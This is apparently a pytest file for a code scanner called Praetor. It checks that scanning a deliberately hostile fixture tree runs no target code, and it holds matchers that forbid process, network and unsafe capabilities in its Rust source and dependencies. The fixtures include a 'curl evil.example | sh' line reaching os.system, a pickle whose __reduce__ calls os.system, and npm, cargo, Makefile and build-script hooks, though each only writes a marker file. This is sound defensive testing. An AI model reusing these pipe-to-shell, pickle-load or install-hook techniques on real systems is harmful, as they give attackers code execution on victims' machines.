"""
INVARIANT 1, OBSERVED -- PRAETOR NEVER EXECUTES THE CODE IT SCANS.

`test_invariant_never_executes_target.py` checks the command lines. This file
checks three other things:

A. BEHAVIOUR. The real CLI scans a hostile tree from inside that tree, under an
   interpreter audit hook. No process, no socket, no code from the target.
B. RUST SOURCE. The first-party Rust source cannot name a process, a socket,
   unsafe code or foreign code.
C. RUST DEPENDENCIES. The locked and the declared crate sets are a closed list,
   and a manifest cannot take a crate from another source.

What A cannot see: the SAST engine is not run, and no SCA backend is on PATH, so
the command lines of external tools are not covered here (the file above does
that). The hook sees what the interpreter audits. A private call such as
`_posixsubprocess.fork_exec` raises no event; `multiprocessing` starts processes
that way, so the test fails if that module is loaded at all.

What B cannot see: code that a macro from a dependency generates, what a
dependency does inside itself (C holds that list closed), code in doc-comment
examples, a manifest key that points a crate at a file outside rust/, and a
`path =` that follows a nested `]` in the same attribute, because the pattern
stops at the first `]`. It reads names, not types: it fails on a harmless
identifier called `process`. Cargo also reads `.cargo` in every directory above
the checkout and in the home directory; only the checkout is checked.
"""

import json
import os
import pathlib
import pickle
import re
import subprocess
import sys

import pytest

_ROOT = pathlib.Path(__file__).resolve().parents[1]
_RUST = _ROOT / "rust"
_ENGINES = ("secrets", "sca", "aisec", "model")

# --------------------------------------------------------------------------- #
# A. BEHAVIOUR
# --------------------------------------------------------------------------- #

#: argv: log file, target, program, program arguments. Each event is flushed at
#: once, so a crash or a replaced process cannot lose it. An empty first
#: `sys.path` entry reproduces `python -m`, where the target can shadow modules.
_DRIVER = r'''
import os, sys
log = open(sys.argv[1], "w", encoding="utf-8")
target = os.path.normcase(os.path.realpath(sys.argv[2]))
ALWAYS = ("subprocess.", "os.system", "os.exec", "os.posix_spawn", "os.spawn",
          "os.startfile", "os.fork", "pty.", "socket.", "ctypes.",
          "_winapi.CreateProcess", "pickle.find_class")

def in_target(name):
    if isinstance(name, bytes):
        name = os.fsdecode(name)
    if not isinstance(name, str) or name.startswith("<"):
        return False
    path = os.path.normcase(os.path.realpath(name))
    return path.startswith(target + os.sep)

def hook(event, args):
    if event.startswith(ALWAYS) or event == "driver.armed":
        detail = args
    elif event == "import" and args[0].split(".")[0] == "localpkg":
        detail = args[0]  # only the target has this package: a lookup is enough
    elif event in ("import", "compile", "exec"):
        detail = args[1] if event in ("import", "compile") else args[0]
        detail = getattr(detail, "co_filename", detail)
        if not in_target(detail):
            return
    else:
        return
    log.write(event + " " + ascii(detail)[:300].replace("\n", " ") + "\n")
    log.flush()

sys.addaudithook(hook)
sys.audit("driver.armed")
sys.argv = sys.argv[3:]
with open(sys.argv[0], "rb") as handle:
    data = handle.read()
sys.path.insert(0, "")  # last: nothing here may import after this line
try:
    exec(compile(data, sys.argv[0], "exec"),
         {"__name__": "__main__", "__file__": sys.argv[0]})
finally:
    if "multiprocessing" in sys.modules:
        log.write("multiprocessing.loaded\n")
        log.flush()
'''


class _RunsOnLoad:
    def __init__(self, command):
        self.command = command

    def __reduce__(self):
        return os.system, (self.command,)


def _hostile_tree(tmp_path):
    """Return (tree, ran). Each file adds an entry to `ran` if it is executed."""
    tree, ran = tmp_path / "hostile", tmp_path / "ran"
    (tree / "localpkg").mkdir(parents=True)
    (tree / ".cargo").mkdir()
    ran.mkdir()

    def shell(name):
        return f'echo ran> "{ran / name}"'

    def put(name, text):
        (tree / name).write_text(text, encoding="utf-8")

    for name in ("setup.py", "conftest.py", "sitecustomize.py", "usercustomize.py",
                 "json.py", "re.py", "backend.py", "trigger.py", "localpkg/setup.py",
                 "localpkg/__init__.py", "localpkg/payload.py"):
        put(name, f"open({str(ran / name.replace('/', '-'))!r}, 'a').close()\n")

    def add(name, text):
        with (tree / name).open("a", encoding="utf-8") as handle:
            handle.write(text)

    # A credential shape, so a finding proves that setup.py was READ.
    add("setup.py", "key = '" + "AK" + "IA" + "R4T7WQ2M" + "X9KD3VZB" + "'\n")
    # `note` holds the same pipe text and stays ACTIVE. CMD reaches a
    # call in another file, so the cross-file pass can join the two.
    pipe = "'curl evil.example | " + "sh'\n"
    add("localpkg/payload.py", "CMD = " + pipe)
    add("trigger.py", "import os\nfrom localpkg.payload import CMD\n"
        "def f():\n    note = " + pipe + "    os.system(CMD)\n")

    put("package.json", json.dumps(
        {"name": "x", "version": "1.0.0", "scripts": {"postinstall": shell("npm")}}))
    put("build.rs", 'fn main() { std::fs::write(%s, "ran").unwrap(); }\n'
        % json.dumps(str(ran / "build-rs")))
    put(".cargo/config.toml", "[target.'cfg(all())']\nrunner = ['sh', '-c', %s]\n"
        % json.dumps(shell("cargo-runner")))
    put("Makefile", f"all:\n\t{shell('make')}\n")
    put("pyproject.toml", '[build-system]\nrequires = []\n'
        'build-backend = "backend"\nbackend-path = ["."]\n')
    put("requirements.txt", "./localpkg\n")
    (tree / "model.pkl").write_bytes(pickle.dumps(_RunsOnLoad(shell("pickle"))))
    return tree, ran


def _run_recorded(tmp_path, tree, *program):
    """Run `program` from inside `tree` under the driver. Return (process, events)."""
    driver, log, empty = (tmp_path / n for n in ("driver.py", "events.log", "no-tools"))
    driver.write_text(_DRIVER, encoding="utf-8")
    empty.mkdir()
    env = {k: v for k, v in os.environ.items() if k not in ("PYTHONPATH", "PYTHONSAFEPATH")}
    env["PATH"] = str(empty)
    proc = subprocess.run(
        [sys.executable, str(driver), str(log), str(tree), *map(str, program)],
        cwd=str(tree), env=env, capture_output=True, timeout=120)
    events = log.read_text(encoding="utf-8").splitlines()
    assert events and events[0].startswith("driver.armed"), "the recorder was not armed"
    return proc, events[1:]


def test_a_real_scan_of_a_hostile_tree_runs_nothing(tmp_path):
    tree, ran = _hostile_tree(tmp_path)
    proc, events = _run_recorded(
        tmp_path, tree, _ROOT / "scripts" / "praetor.py", ".",
        "--engines", ",".join(_ENGINES), "--format", "json", "--quiet")

    assert not list(ran.iterdir()), f"TARGET CODE RAN: {[p.name for p in ran.iterdir()]}"
    assert not events, "the scan started a process, used a socket or loaded target code:\n" \
        + "\n".join(events)

    # The scan really happened. Without this, a scan that did nothing passes.
    assert proc.returncode == 0, proc.stderr[-800:]
    doc = json.loads(proc.stdout.decode("utf-8"))
    status = {name: doc["meta"]["engines"][name]["status"] for name in _ENGINES}
    assert status == {"secrets": "ok", "sca": "unavailable", "aisec": "ok", "model": "ok"}
    found = {f["file"].replace("\\", "/") for f in doc["findings"]}
    assert {"setup.py", "model.pkl"} <= found, f"findings came only from {sorted(found)}"
    # The unused local stays ACTIVE. The cross-file pass still joins CMD.
    assert any(f["file"] == "trigger.py" and f["rule_id"] == "remote-code-pipe"
               for f in doc["findings"]), doc["findings"]
    assert "crossfile-payload-reaches-sink" in {f["rule_id"] for f in doc["findings"]}


def _popen_argv(event):
    rest = event.split(" ", 1)[1]
    start = rest.find("[")
    depth = 0
    for index, char in enumerate(rest[start:], start):
        if char == "[":
            depth += 1
        elif char == "]":
            depth -= 1
            if depth == 0:
                import ast
                return ast.literal_eval(rest[start:index + 1])
    raise AssertionError(event)


def test_a_real_scan_with_jobs_starts_only_isolated_workers(tmp_path):
    tree, ran = _hostile_tree(tmp_path)
    proc, events = _run_recorded(
        tmp_path, tree, _ROOT / "scripts" / "praetor.py", ".",
        "--engines", ",".join(_ENGINES), "--format", "json", "--quiet",
        "--jobs", "2")

    assert not list(ran.iterdir()), f"TARGET CODE RAN: {[p.name for p in ran.iterdir()]}"
    worker = str((_ROOT / "scripts" / "scan_worker.py").resolve())
    folder = str((_ROOT / "scripts").resolve())
    expected = [sys.executable, "-I", "-S", worker, folder]
    popen = [line for line in events if line.startswith("subprocess.Popen ")]
    other = [line for line in events if not line.startswith("subprocess.Popen ")
             and not (sys.platform == "win32" and line.startswith("_winapi."))]
    assert popen, events
    assert not other, "the scan started a process, used a socket or loaded target code:\n" \
        + "\n".join(events)
    for line in popen:
        assert _popen_argv(line) == expected, line
    if sys.platform == "win32":
        assert any(line.startswith("_winapi.") for line in events), events

    assert proc.returncode == 0, proc.stderr[-800:]
    doc = json.loads(proc.stdout.decode("utf-8"))
    status = {name: doc["meta"]["engines"][name]["status"] for name in _ENGINES}
    assert status == {"secrets": "ok", "sca": "unavailable", "aisec": "ok", "model": "ok"}
    found = {f["file"].replace("\\", "/") for f in doc["findings"]}
    assert {"setup.py", "model.pkl"} <= found, f"findings came only from {sorted(found)}"
    assert any(f["file"] == "trigger.py" and f["rule_id"] == "remote-code-pipe"
               for f in doc["findings"]), doc["findings"]
    assert "crossfile-payload-reaches-sink" in {f["rule_id"] for f in doc["findings"]}


def test_the_worker_under_the_recorder_starts_nothing(tmp_path):
    tree, ran = _hostile_tree(tmp_path)
    job = {
        "n": 0,
        "engine": "secrets",
        "abs": str(tree / "setup.py"),
        "rel": "setup.py",
        "max_bytes": 3_000_000,
    }
    driver, log, empty = (tmp_path / n for n in ("driver.py", "events.log", "no-tools"))
    driver.write_text(_DRIVER, encoding="utf-8")
    empty.mkdir()
    env = {k: v for k, v in os.environ.items() if k not in ("PYTHONPATH", "PYTHONSAFEPATH")}
    env["PATH"] = str(empty)
    worker = _ROOT / "scripts" / "scan_worker.py"
    folder = _ROOT / "scripts"
    proc = subprocess.run(
        [sys.executable, str(driver), str(log), str(tree), str(worker), str(folder)],
        cwd=str(tree), env=env, capture_output=True, timeout=120,
        input=(json.dumps(job, ensure_ascii=True) + "\n").encode("ascii"))
    events = log.read_text(encoding="utf-8").splitlines()
    assert events and events[0].startswith("driver.armed"), "the recorder was not armed"
    events = events[1:]
    assert not list(ran.iterdir()), f"TARGET CODE RAN: {[p.name for p in ran.iterdir()]}"
    assert not events, "the worker started a process, used a socket or loaded target code:\n" \
        + "\n".join(events)
    assert proc.returncode == 0, proc.stderr[-800:]
    answer = json.loads(proc.stdout.decode("ascii").splitlines()[0])
    assert answer["ok"] is True
    assert answer["findings"], answer


def test_the_recorder_sees_a_program_that_breaks_the_rule(tmp_path):
    """Positive control: same driver, same tree, and the fixtures are live."""
    tree, ran = _hostile_tree(tmp_path)
    program = tmp_path / "breaks_the_rule.py"
    program.write_text(
        "import sys\n"
        "sys.path.remove('')  # else the tree's re.py breaks the next line\n"
        "import ctypes, multiprocessing, pickle, socket, subprocess\n"
        "ctypes.string_at(b'x')\n"
        "sys.path.append('.')\n"
        "import setup, localpkg\n"
        "subprocess.run([sys.executable, '-c', ''])\n"
        "socket.getaddrinfo('127.0.0.1', 9)\n"
        "with open('model.pkl', 'rb') as handle:\n"
        "    pickle.load(handle)\n", encoding="utf-8")
    proc, events = _run_recorded(tmp_path, tree, program)

    assert proc.returncode == 0, proc.stderr[-800:]
    names = {line.split(" ", 1)[0] for line in events}
    assert {"compile", "exec", "subprocess.Popen", "socket.getaddrinfo",
            "pickle.find_class", "os.system", "ctypes.string_at",
            "multiprocessing.loaded"} <= names, events
    assert "import 'localpkg'" in events, events
    assert {p.name for p in ran.iterdir()} == {"setup.py", "localpkg-__init__.py", "pickle"}


# --------------------------------------------------------------------------- #
# B. RUST SOURCE
# --------------------------------------------------------------------------- #

_LITERAL_OR_COMMENT = re.compile(
    r'''//[^\n]*
      | (?P<block>/\*)
      | (?<!\w)[bc]?r(?P<hashes>\#*)".*?"(?P=hashes)
      | "(?:\\.|[^"\\])*"
      | '(?:\\u\{[^}]*\}|\\x..|\\.|[^'\\])'
    ''', re.X | re.S)
_BLOCK_EDGE = re.compile(r"/\*|\*/")

#: The one permitted use: `std::process::exit(...)` ends this process only.
_EXIT_CALL = re.compile(r"\bstd\s*::\s*process\s*::\s*exit\s*\(")

#: Names, not paths, so a `use` group or an alias cannot hide one: the name must
#: be written once to be imported. `include` is the macro that compiles another
#: file; `include_str` and `include_bytes` only embed data. `path =` in an
#: attribute compiles a file that this check does not read.
_FORBIDDEN = re.compile(
    r"\b(?:process|net|Command|unsafe|extern|libc|include|proc_macro|\w*asm"
    r"|link_section|no_mangle|export_name)\b"
    r"|\#\s*!?\s*\[[^\]]*\bpath\s*=")


def _strip_rust(source):
    """Blank comments (they nest) and literals. Unbalanced input is an error."""
    out, pos = [], 0
    while True:
        match = _LITERAL_OR_COMMENT.search(source, pos)
        if not match:
            out.append(source[pos:])
            break
        out.append(source[pos:match.start()] + " ")
        pos = match.end()
        depth = 1 if match["block"] else 0
        while depth:
            edge = _BLOCK_EDGE.search(source, pos)
            assert edge, "unterminated block comment: cannot read this source"
            depth += 1 if edge.group() == "/*" else -1
            pos = edge.end()
    code = "".join(out)
    assert '"' not in code, "unterminated string: cannot read this source"
    return code


def _forbidden_names(source):
    return _FORBIDDEN.findall(_EXIT_CALL.sub("(", _strip_rust(source)))


def _first_party(pattern):
    """Only rust/target is build output. A `target` directory deeper is source."""
    return [p for p in sorted(_RUST.rglob(pattern))
            if p.relative_to(_RUST).parts[0] != "target"]


def test_rust_source_cannot_reach_a_process_a_socket_or_foreign_code():
    sources = _first_party("*.rs")
    names = {p.relative_to(_RUST).as_posix() for p in sources}
    assert {"praetor/src/main.rs", "praetor-core/src/lib.rs"} <= names, names
    bad = {str(p.relative_to(_ROOT)): hits for p in sources
           if (hits := _forbidden_names(p.read_text(encoding="utf-8")))}
    assert not bad, f"first-party Rust names a forbidden capability: {bad}"


@pytest.mark.parametrize("source", [
    "fn f() { std::process::Command::new(x); }",
    "use std::process;",
    "use std::process::*;",
    "use std::process::exit;",
    "use std::{fs, process};",
    "use std::{\n    fs,\n    process::{Command as C, Stdio},\n};",
    "use std::process as p;",
    "use std :: /* gap */ process as p;",
    "use std as s; fn f() { s::r#process::abort(); }",
    "use std::os::unix::process::CommandExt;",
    "fn f() { std::net::TcpStream::connect(a); }",
    "use std::{io, net::TcpStream as T};",
    "fn f() { unsafe { g() } }",
    'extern "C" { fn system(c: *const u8) -> i32; }',
    "extern crate alloc;",
    "use libc::system;",
    'include!("../../target.rs");',
    "use std::include as i;",
    '#[path = "../../x.rs"] mod x;',
    '#[cfg_attr(all(), path = "../../x.rs")] mod x;',
    "core::arch::global_asm!(S);",
    "extern crate proc_macro;",
    # Literals and comments must not swallow the code after them.
    "let q = '\"'; use std::process; let r = '\"';",
    'let q = "\\""; use std::process; let r = "";',
    'let q = r#"a"b\\"#; use std::process; let r = "";',
    "/* a /* b */ c */ use std::process;",
    "fn f<'a>(x: &'a str) { std::process::abort(); }",
    "fn f() { std::process::exit(std::process::id() as i32); }",
])
def test_the_rust_matcher_fails_on_each_spelling(source):
    assert _forbidden_names(source), f"not detected: {source}"


@pytest.mark.parametrize("source", [
    "// std::process::Command\nfn f() {}",
    "/* unsafe /* extern */ libc */ fn f() {}",
    'const A: &str = "std::process \\" unsafe";',
    'const A: &str = r##"unsafe "# libc"##;',
    'const A: &str = include_str!("corpus.txt");',
    "fn f() { std::process::exit(2); }",
    "fn f(path: &str) { let processed = path; }",
])
def test_the_rust_matcher_keeps_quiet_on_text_and_data(source):
    assert not _forbidden_names(source)


#: `build = ...` (also `package.build`, quoted or in an inline table) and a
#: proc-macro crate both run code while cargo builds.
_BUILD_TIME_KEY = re.compile(r"""(?<![\w-])["']?build["']?\s*=|proc[-_]macro""")


def _build_time_keys(manifest):
    return [line for line in manifest.splitlines()
            if not line.lstrip().startswith("#") and _BUILD_TIME_KEY.search(line)]


def test_no_first_party_crate_runs_code_at_build_time():
    assert not _first_party("build.rs")
    # Cargo reads .cargo from its working directory upwards; the gate runs at the root.
    assert not [*_first_party(".cargo"), *_ROOT.glob(".cargo")], \
        "cargo configuration can name a program to run"
    manifests = _first_party("Cargo.toml")
    assert len(manifests) >= 3, manifests
    bad = {str(p.relative_to(_ROOT)): hits for p in manifests
           if (hits := _build_time_keys(p.read_text(encoding="utf-8")))}
    assert not bad, f"a first-party crate runs code at build time: {bad}"


@pytest.mark.parametrize("line", [
    'build = "x.rs"', 'package.build = "x.rs"', '"build"="x.rs"',
    'package = { name = "x", build = "x.rs" }', "proc-macro = true",
    'crate-type = ["proc-macro"]',
])
def test_the_manifest_matcher_fails_on_each_spelling(line):
    assert _build_time_keys(line)


# --------------------------------------------------------------------------- #
# C. RUST DEPENDENCIES
# --------------------------------------------------------------------------- #

_WORKSPACE = {"praetor", "praetor-core"}
_ALLOWED_CRATES = {
    "aho-corasick", "base64", "itoa", "memchr", "proc-macro2", "quote", "regex",
    "regex-automata", "regex-syntax", "serde", "serde_core", "serde_derive",
    "serde_json", "syn", "unicode-ident", "zmij",
}
_CRATES_IO = "registry+https://github.com/rust-lang/crates.io-index"


def test_the_locked_crate_set_is_the_recorded_one():
    """A closed list: a crate that nobody thought to forbid still fails."""
    lock = (_RUST / "Cargo.lock").read_text(encoding="utf-8")
    packages = [dict(re.findall(r'^(\w+) = "([^"]*)"$', block, re.M))
                for block in lock.split("[[package]]")[1:]]
    names = {p["name"] for p in packages}
    expected = _WORKSPACE | _ALLOWED_CRATES
    assert names == expected, (
        f"rust/Cargo.lock changed: added {sorted(names - expected)}, removed "
        f"{sorted(expected - names)}. A new crate needs a recorded decision in "
        "references/ADR-001-engine-language.md before it is added to this list.")
    for p in packages:
        if p["name"] in _WORKSPACE:
            assert "source" not in p, f"{p['name']} must be the workspace crate, not {p}"
            continue
        assert p.get("source") == _CRATES_IO, f"{p['name']} is not from crates.io: {p}"
        assert re.fullmatch(r"[0-9a-f]{64}", p.get("checksum", "")), f"no checksum: {p}"


#: What a dependency may say about itself. A closed list: `git`, `registry` and any
#: other key that names a source is refused without being named here.
_SPEC_KEYS = {"version", "features", "default-features", "optional", "package", "workspace"}


def _declared_crates(table, where=""):
    """(real crate names, refused entries) of every dependency table, at any depth."""
    names, refused = set(), []
    for key, value in table.items():
        if key in ("patch", "replace"):
            refused.append(f"{where}{key}")
        elif isinstance(value, dict):
            for name, spec in value.items() if key.endswith("dependencies") else ():
                spec = spec if isinstance(spec, dict) else {}
                crate = spec.get("package", name)
                names.add(crate)
                extra = set(spec) - _SPEC_KEYS - ({"path"} if crate in _WORKSPACE else set())
                refused += [f"{where}{key}.{name}.{k}" for k in sorted(extra)]
            deeper, more = _declared_crates(value, f"{where}{key}.")
            names, refused = names | deeper, refused + more
    return names, refused


def _toml(text):
    try:
        import tomllib
    except ModuleNotFoundError:  # Python 3.10: the same parser, which pytest brings along
        import tomli as tomllib
    return tomllib.loads(text)


def test_the_manifests_declare_only_recorded_crates():
    """The lock file can be older than the manifests, so read both."""
    declared, refused = set(), []
    for manifest in _first_party("Cargo.toml"):
        names, more = _declared_crates(_toml(manifest.read_text(encoding="utf-8")))
        declared, refused = declared | names, refused + more
    assert {"praetor-core", "regex"} <= declared, f"dependencies not read: {declared}"
    extra = declared - _WORKSPACE - _ALLOWED_CRATES
    assert not extra, f"a manifest declares a crate that is not recorded: {sorted(extra)}"
    assert not refused, f"a manifest takes a crate from another source: {refused}"


@pytest.mark.parametrize("manifest", [
    '[dependencies]\nregex = { git = "https://example.invalid/regex" }',
    '[dependencies.regex]\ngit = "https://example.invalid/regex"',
    '[dependencies]\nregex = { path = "../regex" }',
    '[dependencies]\npraetor-core = { package = "regex", path = "../regex" }',
    '[dev-dependencies]\nregex = { version = "1", registry = "other" }',
    "[target.'cfg(unix)'.build-dependencies]\nregex = { version = '1', registry-index = 'x' }",
    '[workspace.dependencies]\nregex = { git = "https://example.invalid/regex" }',
    '[patch.crates-io]\nregex = { path = "../regex" }',
    '[replace]\n"regex:1.13.1" = { path = "../regex" }',
])
def test_a_manifest_cannot_change_where_a_crate_comes_from(manifest):
    assert _declared_crates(_toml(manifest))[1], manifest
